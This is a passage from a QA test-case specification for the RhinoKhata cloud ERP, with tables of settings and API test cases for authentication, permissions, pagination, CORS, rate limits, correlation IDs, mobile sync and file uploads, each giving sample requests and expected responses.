| TC-SET-049 | Settings | Workspace language preference | Owner/Admin token | 1. PATCH /api/settings/workspace {"language":"en","dateFormat":"YYYY-MM-DD","numberFormat":"en-np"} | 200, language and format preferences saved |
| TC-SET-050 | Settings | Billing plan â€” free tier | Owner/Admin token | 1. GET /api/settings/billing | 200, "plan": "free", "workspace.plan": "free", limits returned |
| TC-SET-051 | Settings | Billing plan â€” upgrade to pro | Owner/Admin token | 1. POST /api/settings/billing/upgrade {"plan":"pro","paymentMethod":"card"} | 200, plan upgraded to pro, workspace.plan = "pro" |
| TC-SET-052 | Settings | Billing plan â€” downgrade from pro to free | Owner/Admin token | 1. POST /api/settings/billing/downgrade | 200, plan scheduled for downgrade at period end |
| TC-SET-053 | Settings | Billing â€” invoice history | Owner/Admin token | 1. GET /api/settings/billing/invoices | 200, list of billing invoices with status paid/pending |
| TC-SET-054 | Settings | Export workspace data | Owner/Admin token | 1. POST /api/settings/export {"collections":["journal_entries","ledger_accounts","products","customers"],"format":"json"} | 200, export job started, downloadUrl returned |
| TC-SET-055 | Settings | Export workspace follow progress | Owner/Admin token | 1. GET /api/settings/export/{exportJobId}/status | 200, export progress percentage, status (processing/ready) |
| TC-SET-056 | Settings | Import workspace data | Owner/Admin token | 1. POST /api/settings/import {"format":"json","collections":["chart_of_accounts"]} with file | 200, import job started, progress URL returned |
| TC-SET-057 | Settings | Import â€” invalid format | Owner/Admin token | 1. POST /api/settings/import {"format":"invalid"} | 400, "Invalid import format. Must be json or csv" |
| TC-SET-058 | Settings | Clear workspace data | Owner/Admin token | 1. POST /api/settings/clear-data {"collections":["journal_entries"],"confirm":true} | 200, specified collections cleared, backup created |
| TC-SET-059 | Settings | Clear data without confirmation | Owner/Admin token | 1. POST /api/settings/clear-data {"collections":["journal_entries"]} (no confirm flag) | 400, "Confirmation required to clear data" |
| TC-SET-060 | Settings | Get all workspace settings | Owner/Admin token | 1. GET /api/settings/workspace | 200, complete workspace settings object: businessName, PAN, VAT, address, currency, timezone, fiscalYear, tax, notifications, integrations, security |



## Module 4: API Testing, Security, Performance, Mobile & Responsive

**Source**: [03d-api-security-performance-mobile.md](./03d-api-security-performance-mobile.md)

# RhinoKhata Test Case Document â€” Part 3D: API, Security, Performance & Mobile

> **Module**: Cloud ERP Core (RhinoKhata)
> **Total Test Cases**: 400
> **Distribution**: API Testing (150) | Security (100) | Performance (50) | Mobile & Responsive (100)

---

## Abbreviations & Conventions

| Term | Meaning |
|------|---------|
| JWT | JSON Web Token (Bearer) |
| RT | Refresh Token |
| CID | Correlation ID (X-Correlation-ID / X-Request-ID) |
| tp | traceparent header (W3C) |
| api_entry | Central dispatcher at `/api/` |
| PA | Platform Admin token |
| 429 | Rate limit exceeded (Retry-After header) |
| 402 | PaymentRequired (pf-billing-automation) |
| ViewSet | DRF ViewSet (UserViewSet, SaleViewSet, etc.) |

**Base URLs**: `/api/` (all), `/api/v1/` (versioned alias)
**Auth Scheme**: `Authorization: Bearer <jwt>` â€” also `bearer_or_cookie_token` on api_entry
**Rate Limits**: 120 req/min general, 10 req/5min auth routes (per IP)
**Error Format**: `{"error": "..."}` for AppError, `{"detail": "..."}` for DRF errors
**CSRF**: Exempt on api_entry; `X-Requested-With: XMLHttpRequest` required on other endpoints

---

## API Testing (150 Test Cases)

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|-------|--------|-------------|--------------|-------------|-----------------|
| TC-API-001 | API Testing | GET /api/health returns 200 with ok status | None | 1. Send GET /api/health | 200, `{"ok":true,"database":"mongodb","databaseName":"rhinokhata"}`, Content-Type application/json |
| TC-API-002 | API Testing | GET /api/health/ready returns 200 when services up | MongoDB running | 1. Send GET /api/health/ready | 200, `{"status":"ready","database":"connected","cache":"connected"}` |
| TC-API-003 | API Testing | GET /api/health/details returns full health report | All services healthy | 1. Send GET /api/health/details | 200 with keys: database, cache, disk, memory, uptime, version |
| TC-API-004 | API Testing | GET /api/health/ready returns 503 when MongoDB down | MongoDB stopped | 1. Stop MongoDB 2. Send GET /api/health/ready | 503, `{"status":"not_ready","database":"disconnected"}` |
| TC-API-005 | API Testing | GET /api/metrics returns request counters | At least one request served | 1. Send GET /api/health 2. Send GET /api/metrics | 200, body contains `request_count` >= 1, `status_codes` object with 200 key |
| TC-API-006 | API Testing | GET /api/metrics returns request duration histogram | Previous requests completed | 1. Send multiple requests 2. GET /api/metrics | 200, body contains `request_duration_ms` with buckets |
| TC-API-007 | API Testing | GET /api/metrics returns endpoint-specific counters | Requests to various endpoints made | 1. GET /api/health, /api/users, /api/sales 2. GET /api/metrics | 200, `endpoints` object includes health, users, sales keys |
| TC-API-008 | API Testing | GET /api/schema/audit validates all collections | MongoDB has collections with documents | 1. Send GET /api/schema/audit | 200, array of collection analyses with `collection`, `doc_count`, `valid`, `errors` fields |
| TC-API-009 | API Testing | GET /api/schema/audit reports invalid documents | A document has missing required field | 1. Insert doc without `name` in parties 2. GET /api/schema/audit | 200, parties entry has `valid: false`, `errors` array with missing field info |
| TC-API-010 | API Testing | POST /api/auth/login returns 200 with JWT | Valid credentials exist | 1. POST /api/auth/login `{"username":"admin","password":"pass"}` | 200, body contains `access_token`, `refresh_token`, `expires_in: 3600` |
| TC-API-011 | API Testing | POST /api/auth/login returns 401 for wrong password | User exists | 1. POST /api/auth/login `{"username":"admin","password":"wrong"}` | 401, `{"error":"Invalid credentials"}` |
| TC-API-012 | API Testing | POST /api/auth/login returns 401 for nonexistent user | User does not exist | 1. POST /api/auth/login `{"username":"nobody","password":"x"}` | 401, `{"error":"Invalid credentials"}` |
| TC-API-013 | API Testing | POST /api/auth/login returns 429 after 10 failed attempts | Same IP | 1. Send 10 failed logins from same IP 2. Send 11th login | 429, `Retry-After` header present, `{"error":"Too many requests"}` |
| TC-API-014 | API Testing | POST /api/auth/refresh returns 200 with new JWT | Valid refresh token | 1. POST /api/auth/refresh `{"refresh":"<rt>"}` | 200, body contains new `access_token` and `refresh_token` |
| TC-API-015 | API Testing | POST /api/auth/refresh returns 401 with expired refresh token | Expired RT | 1. POST /api/auth/refresh `{"refresh":"<expired_rt>"}` | 401, `{"error":"Refresh token expired"}` |
| TC-API-016 | API Testing | POST /api/auth/refresh returns 401 with revoked refresh token | Revoked RT | 1. Revoke RT in DB 2. POST /api/auth/refresh `{"refresh":"<revoked_rt>"}` | 401, `{"error":"Refresh token revoked"}` |
| TC-API-017 | API Testing | POST /api/auth/logout revokes refresh token | Valid session | 1. POST /api/auth/logout `{"refresh":"<rt>"}` with JWT | 200, `{"ok":true}`, subsequent refresh with RT returns 401 |
| TC-API-018 | API Testing | GET /api/users returns 200 with paginated user list | Users exist | 1. GET /api/users with JWT | 200, body contains `data` array, `page`, `pageSize`, `total` |
| TC-API-019 | API Testing | GET /api/users returns 200 with empty array when no users | No users in DB | 1. GET /api/users with JWT | 200, `{"data":[],"page":1,"pageSize":20,"total":0}` |
| TC-API-020 | API Testing | GET /api/users/:id returns single user | Specific user exists | 1. GET /api/users/507f1f77bcf86cd799439011 with JWT | 200, body contains `_id`, `username`, `email`, `role`, `is_active` |
| TC-API-021 | API Testing | GET /api/users/:id returns 404 for nonexistent user | ID not in DB | 1. GET /api/users/507f1f77bcf86cd799439099 with JWT | 404, `{"error":"User not found"}` |
| TC-API-022 | API Testing | POST /api/users creates a new user (returns 200 per custom dispatch) | Admin JWT | 1. POST /api/users `{"username":"newuser","email":"n@t.com","password":"P@ssw0rd!"}` with admin JWT | 200, body contains created user object with `_id`, `username: "newuser"` |
| TC-API-023 | API Testing | POST /api/users returns 400 with duplicate username | Username exists | 1. POST /api/users `{"username":"admin","email":"x@y.com","password":"P@ssw0rd!"}` with admin JWT | 400, `{"error":"Username already exists"}` |
| TC-API-024 | API Testing | POST /api/users returns 400 with duplicate email | Email exists | 1. POST /api/users `{"username":"unique1","email":"admin@test.com","password":"P@ssw0rd!"}` with admin JWT | 400, `{"error":"Email already exists"}` |
| TC-API-025 | API Testing | PATCH /api/users/:id updates user fields | User exists, admin JWT | 1. PATCH /api/users/507f1f77bcf86cd799439011 `{"email":"new@t.com"}` with admin JWT | 200, body shows `email: "new@t.com"`, other fields unchanged |
| TC-API-026 | API Testing | PATCH /api/users/:id returns 404 for nonexistent user | Bad ID | 1. PATCH /api/users/507f1f77bcf86cd799439099 `{"email":"x@y.com"}` with admin JWT | 404, `{"error":"User not found"}` |
| TC-API-027 | API Testing | DELETE /api/users/:id soft-deletes user | User exists, admin JWT | 1. DELETE /api/users/507f1f77bcf86cd799439011 with admin JWT | 200, `{"ok":true}`, GET /api/users/:id shows `is_active: false, deleted_at: <timestamp>` |
| TC-API-028 | API Testing | DELETE /api/users/:id returns 404 for already deleted user | User already soft-deleted | 1. DELETE /api/users/507f1f77bcf86cd799439011 with admin JWT | 404, `{"error":"User not found"}` |
| TC-API-029 | API Testing | POST /api/users returns 401 without JWT | No auth header | 1. POST /api/users `{"username":"u","password":"P@ssw0rd!"}` without JWT | 401, `{"detail":"Authentication credentials were not provided"}` |
| TC-API-030 | API Testing | GET /api/users returns 401 with expired JWT | JWT past expiry | 1. GET /api/users with expired JWT | 401, `{"detail":"Token is expired"}` |
| TC-API-031 | API Testing | GET /api/users returns 401 with invalid signature JWT | Tampered token | 1. GET /api/users with JWT having altered payload | 401, `{"detail":"Token is invalid"}` |
| TC-API-032 | API Testing | GET /api/users returns 401 with JWT missing sub claim | JWT without sub | 1. Generate JWT without sub 2. GET /api/users with it | 401, `{"detail":"Token is invalid"}` |
| TC-API-033 | API Testing | GET /api/sales returns 403 for user without sales permission | User lacks sales:read | 1. Login as viewer-only user 2. GET /api/sales | 403, `{"error":"Insufficient permissions"}` |
| TC-API-034 | API Testing | GET /api/admin/users returns 403 for non-admin | Regular user JWT | 1. Login as regular user 2. GET /api/admin/users | 403, `{"error":"Insufficient permissions"}` |
| TC-API-035 | API Testing | GET /api/sales returns 200 with sale list | Sales exist, user has permission | 1. GET /api/sales with valid JWT | 200, `data` array with sale objects containing `_id`, `invoiceNo`, `party`, `total`, `date` |
| TC-API-036 | API Testing | GET /api/sales/:id returns single sale | Specific sale exists | 1. GET /api/sales/507f1f77bcf86cd799439022 with JWT | 200, body contains `items` array, `party` object, `payments` array |
| TC-API-037 | API Testing | POST /api/sales creates sale record | Party exists, valid items | 1. POST /api/sales `{"party":"<party_id>","items":[{"product":"<prod_id>","qty":2,"rate":100}]}` with JWT | 200, body contains created sale with `invoiceNo`, `total: 200`, `status: "active"` |
| TC-API-038 | API Testing | POST /api/sales returns 400 with invalid party reference | Party ID nonexistent | 1. POST /api/sales `{"party":"507f1f77bcf86cd799439099","items":[]}` with JWT | 400, `{"error":"Party not found"}` |
| TC-API-039 | API Testing | POST /api/sales returns 400 with negative quantity | Items with qty: -1 | 1. POST /api/sales with item having `qty: -1` | 400, `{"error":"Quantity must be positive"}` |
| TC-API-040 | API Testing | PATCH /api/sales/:id updates sale status | Sale exists, status pending | 1. PATCH /api/sales/507f1f77bcf86cd799439022 `{"status":"cancelled"}` with JWT | 200, body shows `status: "cancelled"` |
| TC-API-041 | API Testing | PATCH /api/sales/:id cannot modify locked sale | Sale already invoiced | 1. PATCH /api/sales/507f1f77bcf86cd799439022 where `invoiced: true` `{"status":"cancelled"}` | 400, `{"error":"Cannot modify invoiced sale"}` |
| TC-API-042 | API Testing | DELETE /api/sales/:id hard-deletes sale | Sale exists, admin JWT | 1. DELETE /api/sales/507f1f77bcf86cd799439022 with admin JWT | 200, `{"ok":true}`, subsequent GET returns 404 |
| TC-API-043 | API Testing | GET /api/parties returns party list | Parties exist | 1. GET /api/parties with JWT | 200, `data` array with `_id`, `name`, `type`, `phone`, `balance` |
| TC-API-044 | API Testing | POST /api/parties creates new party | Valid data | 1. POST /api/parties `{"name":"ABC Traders","type":"customer","phone":"+911234567890"}` with JWT | 200, body contains party with `name: "ABC Traders"`, `balance: 0` |
| TC-API-045 | API Testing | PATCH /api/parties/:id updates party balance | Party exists | 1. PATCH /api/parties/507f1f77bcf86cd799439033 `{"openingBalance":5000}` with JWT | 200, body shows `openingBalance: 5000` |
| TC-API-046 | API Testing | GET /api/customers returns customers list | Customers exist | 1. GET /api/customers with JWT | 200, `data` array with `_id`, `name`, `email`, `creditLimit` fields |
| TC-API-047 | API Testing | POST /api/customers creates customer with credit limit | Valid data | 1. POST /api/customers `{"name":"Retail Corp","email":"info@retail.com","creditLimit":100000}` with JWT | 200, body has `creditLimit: 100000`, `outstanding: 0` |
| TC-API-048 | API Testing | GET /api/products returns product list | Products exist | 1. GET /api/products with JWT | 200, `data` array with `_id`, `name`, `sku`, `rate`, `stock` fields |
| TC-API-049 | API Testing | POST /api/products creates product | Valid data | 1. POST /api/products `{"name":"Premium Widget","sku":"PW-001","rate":250,"unit":"pcs"}` with JWT | 200, body contains product with `sku: "PW-001"`, `stock: 0` |
| TC-API-050 | API Testing | POST /api/products returns 400 with duplicate SKU | SKU exists | 1. POST /api/products `{"name":"Another","sku":"PW-001","rate":100}` with JWT | 400, `{"error":"Product with this SKU already exists"}` |
| TC-API-051 | API Testing | PATCH /api/products/:id updates rate | Product exists | 1. PATCH /api/products/507f1f77bcf86cd799439044 `{"rate":300}` with JWT | 200, body shows `rate: 300` |
| TC-API-052 | API Testing | DELETE /api/products/:id hard-deletes product | No sales reference product | 1. DELETE /api/products/507f1f77bcf86cd799439044 with admin JWT | 200, `{"ok":true}`, GET returns 404 |
| TC-API-053 | API Testing | DELETE /api/products/:id returns 400 if referenced in sales | Product used in sales | 1. DELETE /api/products/507f1f77bcf86cd799439044 referenced in a sale | 400, `{"error":"Cannot delete product referenced in sales"}` |
| TC-API-054 | API Testing | GET /api/inventory returns inventory movements | Movements exist | 1. GET /api/inventory with JWT | 200, `data` array with `_id`, `product`, `type`, `qty`, `date` fields |
| TC-API-055 | API Testing | POST /api/inventory creates stock-in movement | Product exists | 1. POST /api/inventory `{"product":"<prod_id>","type":"in","qty":50,"note":"Restock"}` with JWT | 200, body shows `type: "in"`, `qty: 50` |
| TC-API-056 | API Testing | POST /api/inventory returns 400 for stock-out exceeding stock | qty > current stock | 1. POST /api/inventory `{"product":"<prod_id>","type":"out","qty":99999}` with JWT | 400, `{"error":"Insufficient stock"}` |
| TC-API-057 | API Testing | GET /api/journal returns journal entries | Entries exist | 1. GET /api/journal with JWT | 200, `data` array with `_id`, `narration`, `debit`, `credit`, `date` fields |
| TC-API-058 | API Testing | POST /api/journal creates journal entry | Valid accounts | 1. POST /api/journal `{"narration":"Test entry","entries":[{"account":"<acc_id>","debit":1000},{"account":"<acc_id2>","credit":1000}]}` with JWT | 200, body shows balanced entry, `narration: "Test entry"` |
| TC-API-059 | API Testing | POST /api/journal returns 400 for unbalanced entry | Debit != Credit | 1. POST /api/journal with entries having debit 100, credit 90 | 400, `{"error":"Journal entry is not balanced"}` |
| TC-API-060 | API Testing | GET /api/accounts returns chart of accounts | Accounts exist | 1. GET /api/accounts with JWT | 200, `data` array with `code`, `name`, `group`, `openingBalance` fields |
| TC-API-061 | API Testing | POST /api/accounts creates new account group | Valid parent | 1. POST /api/accounts `{"name":"Fixed Assets","group":"Assets","code":"1.1"}` with admin JWT | 200, body contains account with `code: "1.1"`, `group: "Assets"` |
| TC-API-062 | API Testing | GET /api/trial-balance returns trial balance | Transactions exist | 1. GET /api/trial-balance with JWT | 200, body contains `accounts` array with `code`, `name`, `debit`, `credit`, `balance` |
| TC-API-063 | API Testing | GET /api/trial-balance returns balanced totals (debit == credit) | Valid data | 1. GET /api/trial-balance with JWT | 200, `totalDebit` equals `totalCredit` |
| TC-API-064 | API Testing | GET /api/pl returns profit and loss statement | Period transactions exist | 1. GET /api/pl?from=2026-01-01&to=2026-06-30 with JWT | 200, body contains `income`, `expenses`, `grossProfit`, `netProfit` |
| TC-API-065 | API Testing | GET /api/balance-sheet returns balance sheet | Accounts with balances | 1. GET /api/balance-sheet?asOn=2026-06-30 with JWT | 200, body contains `assets`, `liabilities`, `equity`, `totalAssets == totalLiabilities+Equity` |
| TC-API-066 | API Testing | POST /api/reports/sales generates sales report | Sales exist | 1. POST /api/reports/sales `{"from":"2026-01-01","to":"2026-06-30","groupBy":"month"}` with JWT | 200, body contains array with monthly aggregates, `totalSales`, `count` |
| TC-API-067 | API Testing | POST /api/reports/purchase generates purchase report | Purchases exist | 1. POST /api/reports/purchase `{"from":"2026-01-01","to":"2026-06-30"}` with JWT | 200, body contains purchase summaries with `totalPurchase`, `supplierWise` breakdown |
| TC-API-068 | API Testing | POST /api/reports/stock generates stock report | Products with stock | 1. POST /api/reports/stock with JWT | 200, body contains `products` array with `sku`, `name`, `currentStock`, `stockValue` |
| TC-API-069 | API Testing | POST /api/reports/stock returns 402 when workspace expired | Workspace Expired, pf-billing-automation on | 1. POST /api/reports/stock with JWT from expired workspace | 402, `{"error":"Payment required. Workspace is expired"}` |
| TC-API-070 | API Testing | POST /api/reports/advanced returns 403 without pf-advanced-reports | Feature flag off | 1. POST /api/reports/advanced with JWT, flag disabled | 403, `{"error":"Advanced reports feature not available"}` |
| TC-API-071 | API Testing | GET /api/bootstrap returns workspace bootstrap data | User has active workspace | 1. GET /api/bootstrap with JWT | 200, body contains `user`, `workspace`, `accounts`, `products`, `parties`, `settings` |
| TC-API-072 | API Testing | GET /api/bootstrap returns 402 for expired workspace | Workspace expired | 1. GET /api/bootstrap with JWT from expired workspace | 402, `{"error":"Payment required"}` |
| TC-API-073 | API Testing | GET /api/?page=2&pageSize=10 returns paginated results | More than 10 records exist | 1. GET /api/users?page=2&pageSize=10 with JWT | 200, `page: 2`, `pageSize: 10`, max 10 items in `data` |
| TC-API-074 | API Testing | GET /api/?pageSize=0 returns 400 | Invalid pageSize | 1. GET /api/users?pageSize=0 with JWT | 400, `{"error":"pageSize must be between 1 and 100"}` |
| TC-API-075 | API Testing | GET /api/?pageSize=200 returns 400 | pageSize exceeds max | 1. GET /api/users?pageSize=200 with JWT | 400, `{"error":"pageSize must be between 1 and 100"}` |
| TC-API-076 | API Testing | GET /api/users?search=admin filters results | Users with "admin" in name exist | 1. GET /api/users?search=admin with JWT | 200, `data` contains only users where username/email matches "admin" |
| TC-API-077 | API Testing | GET /api/users?ordering=username sorts ascending | Multiple users exist | 1. GET /api/users?ordering=username with JWT | 200, `data` sorted alphabetically by username ascending |
| TC-API-078 | API Testing | GET /api/users?ordering=-username sorts descending | Multiple users exist | 1. GET /api/users?ordering=-username with JWT | 200, `data` sorted alphabetically by username descending |
| TC-API-079 | API Testing | GET /api/sales?from=2026-01-01&to=2026-01-31 filters by date | Sales in and out of range | 1. GET /api/sales?from=2026-01-01&to=2026-01-31 with JWT | 200, `data` contains only sales with date within range |
| TC-API-080 | API Testing | GET /api/sales?party=<id> filters by party | Sales for specific party | 1. GET /api/sales?party=507f1f77bcf86cd799439033 with JWT | 200, all returned sales have `party._id` matching filter |
| TC-API-081 | API Testing | GET /api/sales?status=active filters by status | Sales with mixed statuses | 1. GET /api/sales?status=active with JWT | 200, all returned sales have `status: "active"` |
| TC-API-082 | API Testing | OPTIONS /api/users returns 204 with CORS headers | None | 1. Send OPTIONS /api/users | 204, headers include `Access-Control-Allow-Origin: *`, `Access-Control-Allow-Methods: GET,POST,PATCH,DELETE,OPTIONS` |
| TC-API-083 | API Testing | OPTIONS /api/sales returns 204 with CORS headers | None | 1. Send OPTIONS /api/sales | 204, headers include `Access-Control-Allow-Origin: *`, `Access-Control-Allow-Headers: Authorization, Content-Type, X-Correlation-ID` |
| TC-API-084 | API Testing | OPTIONS /api/auth/login returns 204 | None | 1. Send OPTIONS /api/auth/login | 204, CORS headers present |
| TC-API-085 | API Testing | CORS preflight with custom origin allowed | None | 1. OPTIONS /api/users with Origin: https://app.rhinopeak.com | 204, `Access-Control-Allow-Origin: https://app.rhinopeak.com` |
| TC-API-086 | API Testing | CORS preflight with disallowed origin rejected | None | 1. OPTIONS /api/users with Origin: https://evil.com | 204, `Access-Control-Allow-Origin` does NOT match evil.com (or absent) |
| TC-API-087 | API Testing | Correlation ID from X-Correlation-ID header is echoed back | None | 1. GET /api/health with X-Correlation-ID: "my-cid-001" | 200, response header `X-Correlation-ID: my-cid-001` |
| TC-API-088 | API Testing | Correlation ID from X-Request-ID header is echoed back | None | 1. GET /api/health with X-Request-ID: "req-abc-123" | 200, response header `X-Request-ID: req-abc-123` |
| TC-API-089 | API Testing | Auto-generated Correlation ID when no header sent | None | 1. GET /api/health without any CID header | 200, response has `X-Correlation-ID` with a uuid4-format value |
| TC-API-090 | API Testing | Correlation ID propagates through chained requests | CID received | 1. GET /api/health with X-Correlation-ID: "chain-test" 2. Check server logs | 200, server logs show `correlation_id: chain-test` for the request |
| TC-API-091 | API Testing | W3C traceparent header propagation | None | 1. GET /api/health with traceparent: "00-0af7651916cd43dd8448eb211c80319c-b7ad6b7169203331-01" | 200, response header `traceparent` present in same format |
| TC-API-092 | API Testing | Trace context version validation â€” invalid version rejected | None | 1. GET /api/health with traceparent: "ff-0af7651916cd43dd8448eb211c80319c-b7ad6b7169203331-01" | 200 (graceful), traceparent not echoed back |
| TC-API-093 | API Testing | POST unsupported endpoint returns 405 | None | 1. POST /api/health | 405, `{"error":"Method Not Allowed"}` |
| TC-API-094 | API Testing | PUT on ViewSet without PUT support returns 405 | None | 1. PUT /api/users/507f1f77bcf86cd799439011 with JWT | 405, `{"error":"Method Not Allowed"}` |
| TC-API-095 | API Testing | DELETE on read-only endpoint returns 405 | None | 1. DELETE /api/trial-balance with admin JWT | 405, `{"error":"Method Not Allowed"}` |
| TC-API-096 | API Testing | GET /api/nonexistent returns 404 | No route | 1. GET /api/thisDoesNotExist | 404, `{"error":"Not found"}` |
| TC-API-097 | API Testing | General rate limit at 121st request returns 429 | 120 requests sent in 1 min | 1. Fire 120 rapid GET /api/health 2. Send 121st | 429, `{"error":"Rate limit exceeded. Try again in <seconds>"}`, Retry-After header |
| TC-API-098 | API Testing | Auth rate limit (10th+ login in 5 min) returns 429 | 10 login attempts from same IP | 1. POST /api/auth/login 10 times 2. Send 11th | 429, `{"error":"Too many authentication attempts"}` |
| TC-API-099 | API Testing | Rate limit resets after window expires | Rate limited | 1. Trigger rate limit 2. Wait Retry-After seconds 3. Send request | 200 (or normal response for endpoint) |
| TC-API-100 | API Testing | GET /api/v1/health works as versioned alias | None | 1. GET /api/v1/health | 200, same response as /api/health |
| TC-API-101 | API Testing | GET /api/v1/users returns users via versioned route | Users exist | 1. GET /api/v1/users with JWT | 200, same paginated user list as /api/users |
| TC-API-102 | API Testing | POST /api/v1/sales creates sale via versioned route | Party and product exist | 1. POST /api/v1/sales with valid payload and JWT | 200, sale created successfully |
| TC-API-103 | API Testing | X-API-Version header returns version info | None | 1. GET /api/health with X-API-Version: "1.0" | 200, response header `X-API-Version` present |
| TC-API-104 | API Testing | Platform admin token bypasses regular permission checks | PA token issued | 1. GET /api/admin/users with PA JWT | 200, access granted to admin-only route |
| TC-API-105 | API Testing | Platform admin can access any workspace data | PA token | 1. GET /api/workspace/admin/settings with PA JWT | 200, workspace settings returned |
| TC-API-106 | API Testing | Platform admin cannot be deleted via DELETE /api/users/:id | PA user | 1. DELETE /api/users/<PA_user_id> with PA JWT | 400, `{"error":"Cannot delete platform admin user"}` |
| TC-API-107 | API Testing | Bulk create products via POST /api/products/bulk | Array of products | 1. POST /api/products/bulk `{"items":[{"name":"P1","sku":"B001","rate":10},{"name":"P2","sku":"B002","rate":20}]}` with admin JWT | 200, body contains `created: 2`, `errors: []`, products in DB |
| TC-API-108 | API Testing | Bulk create returns partial errors for some items | Mixed valid/invalid | 1. POST /api/products/bulk with one valid and one duplicate SKU | 200, `created: 1`, `errors` array with details for duplicate |
| TC-API-109 | API Testing | Bulk update parties via PATCH /api/parties/bulk | Multiple party IDs | 1. PATCH /api/parties/bulk `{"items":[{"_id":"<id1>","name":"Updated1"},{"_id":"<id2>","name":"Updated2"}]}` with admin JWT | 200, `updated: 2`, both parties reflect new names |
| TC-API-110 | API Testing | Bulk delete sales via DELETE /api/sales/bulk | Multiple sale IDs | 1. DELETE /api/sales/bulk `{"ids":["<id1>","<id2>"]}` with admin JWT | 200, `deleted: 2`, GET for each returns 404 |
| TC-API-111 | API Testing | File upload POST /api/upload/document accepts PDF | Valid PDF | 1. POST /api/upload/document with multipart file "invoice.pdf" (PDF, <5MB) and JWT | 200, body contains `url`, `filename: "invoice.pdf"`, `mime: "application/pdf"` |
| TC-API-112 | API Testing | File upload rejects files > 5MB | File too large | 1. POST /api/upload/document with 6MB file | 400, `{"error":"File too large. Maximum size is 5MB"}` |
| TC-API-113 | API Testing | File upload rejects dangerous extensions | .exe, .js, .sh file | 1. POST /api/upload/document with "script.exe" | 400, `{"error":"File type not allowed"}` |
| TC-API-114 | API Testing | File upload image for receipt via POST /api/upload/receipt | Valid JPEG | 1. POST /api/upload/receipt with image/jpeg file and JWT | 200, body contains receipt URL, `mime: "image/jpeg"` |
| TC-API-115 | API Testing | Mobile bootstrap via /api/mobile/bootstrap returns 200 | pf-mobile-api enabled | 1. GET /api/mobile/bootstrap with valid JWT | 200, body contains compact bootstrap data with `user`, `workspace`, `products`, `parties` |
| TC-API-116 | API Testing | Mobile bootstrap returns 403 without pf-mobile-api | Feature flag off | 1. GET /api/mobile/bootstrap with valid JWT, flag disabled | 403, `{"error":"Mobile API not available"}` |
| TC-API-117 | API Testing | Mobile bootstrap returns 401 without token | No JWT | 1. GET /api/mobile/bootstrap without Authorization header | 401, `{"detail":"Authentication credentials were not provided"}` |
| TC-API-118 | API Testing | /api/mobile/sales strips namespace and dispatches to SalesViewSet | pf-mobile-api enabled | 1. GET /api/mobile/sales with valid JWT | 200, same response as /api/sales (list of sales) |
| TC-API-119 | API Testing | /api/mobile/sales/:id returns single sale via mobile gateway | pf-mobile-api enabled | 1. GET /api/mobile/sales/507f1f77bcf86cd799439022 with JWT | 200, same as GET /api/sales/:id |
| TC-API-120 | API Testing | /api/mobile/parties works via mobile gateway | Parties exist | 1. GET /api/mobile/parties with JWT | 200, same response as /api/parties |
| TC-API-121 | API Testing | /api/mobile/products works via mobile gateway | Products exist | 1. GET /api/mobile/products with JWT | 200, same response as /api/products |
| TC-API-122 | API Testing | POST /api/mobile/sales creates sale from mobile | Valid mobile payload | 1. POST /api/mobile/sales `{"party":"<id>","items":[{"product":"<id>","qty":1,"rate":100}]}` with JWT | 200, sale created, returns sale object |
| TC-API-123 | API Testing | GET /api/mobile/bootstrap?compact=true returns minimal data | pf-mobile-api enabled | 1. GET /api/mobile/bootstrap?compact=true with JWT | 200, response has only essential fields: `user`, `products`, `parties`, no full account chart |
| TC-API-124 | API Testing | Mobile sync push: POST /api/mobile/sync/push | Pending local changes | 1. POST /api/mobile/sync/push `{"changes":[{"collection":"sales","operation":"create","data":{...}}]}` with JWT | 200, `applied: 1`, `errors: []`, `conflicts: []` |
| TC-API-125 | API Testing | Mobile sync push with conflicts returns conflict details | Server has newer version | 1. POST /api/mobile/sync/push with stale `updatedAt` | 200, `applied: 0`, `conflicts` array with `_id`, `serverVersion`, `clientVersion` |
| TC-API-126 | API Testing | Mobile sync pull: POST /api/mobile/sync/pull | Server changes exist | 1. POST /api/mobile/sync/pull `{"lastSync":"2026-06-25T00:00:00Z","collections":["sales","products"]}` with JWT | 200, `changes` array with records updated after lastSync |
| TC-API-127 | API Testing | Mobile sync pull with empty lastSync returns all records | None | 1. POST /api/mobile/sync/pull `{"collections":["products"]}` | 200, `changes` contains all products |
| TC-API-128 | API Testing | Mobile offline queue: GET /api/mobile/queue returns pending | Pending offline ops | 1. POST /api/mobile/sync/push with network failure 2. GET /api/mobile/queue | 200, `queue` array with pending operations |
| TC-API-129 | API Testing | POST /api/mobile/auth/login returns compact JWT | Valid mobile credentials | 1. POST /api/mobile/auth/login `{"username":"mobileuser","password":"Mob!le123"}` | 200, body with `access_token`, `refresh_token`, `token_type: "Bearer"` |
| TC-API-130 | API Testing | POST /api/mobile/devices registers device token | User JWT | 1. POST /api/mobile/devices `{"device_token":"fcm-token-xyz","platform":"android"}` with JWT | 200, `{"ok":true,"device_id":"<id>"}` |
| TC-API-131 | API Testing | DELETE /api/mobile/devices/:id unregisters device | Device registered | 1. POST /api/mobile/devices then DELETE with device_id | 200, `{"ok":true}`, device no longer receives push |
| TC-API-132 | API Testing | API returns 200 (not 201) for POST creating resources | Custom dispatch behavior | 1. POST /api/parties, POST /api/products, POST /api/sales with JWT | 200 for all (verifies @post decorator returns 200) |
| TC-API-133 | API Testing | AppError returns `{"error": "..."}` format | Any AppError | 1. Trigger AppError (e.g., duplicate SKU) | Body format is `{"error": "message"}`, NOT `{"detail": "..."}` |
| TC-API-134 | API Testing | DRF errors return `{"detail": "..."}` format | DRF validation | 1. Send request without auth to protected endpoint | 401, body is `{"detail": "Authentication credentials were not provided"}` |
| TC-API-135 | API Testing | POST /api/auth/login rate limit counter per IP, not per user | Different users, same IP | 1. Fail login as user1 10 times from IP A 2. Login as user2 from IP A | 11th request returns 429 (rate is per IP) |
| TC-API-136 | API Testing | POST /api/auth/login different IPs have separate counters | Different IPs | 1. Fail login 10 times from IP A 2. Login from IP B | 200 (different IP, separate counter) |
| TC-API-137 | API Testing | Error response includes X-Correlation-ID | Any error | 1. Trigger 400 with X-Correlation-ID: "err-test" | 400, response header `X-Correlation-ID: err-test` |
| TC-API-138 | API Testing | Error response includes X-Request-ID from request header | Any error | 1. Trigger 404 with X-Request-ID: "req-err" | 404, response header `X-Request-ID: req-err` |
| TC-API-139 | API Testing | Concurrent requests get unique correlation IDs | 5 concurrent requests | 1. Fire 5 simultaneous GET /api/health without CID headers | All 200, each response has unique `X-Correlation-ID` (uuid4) |
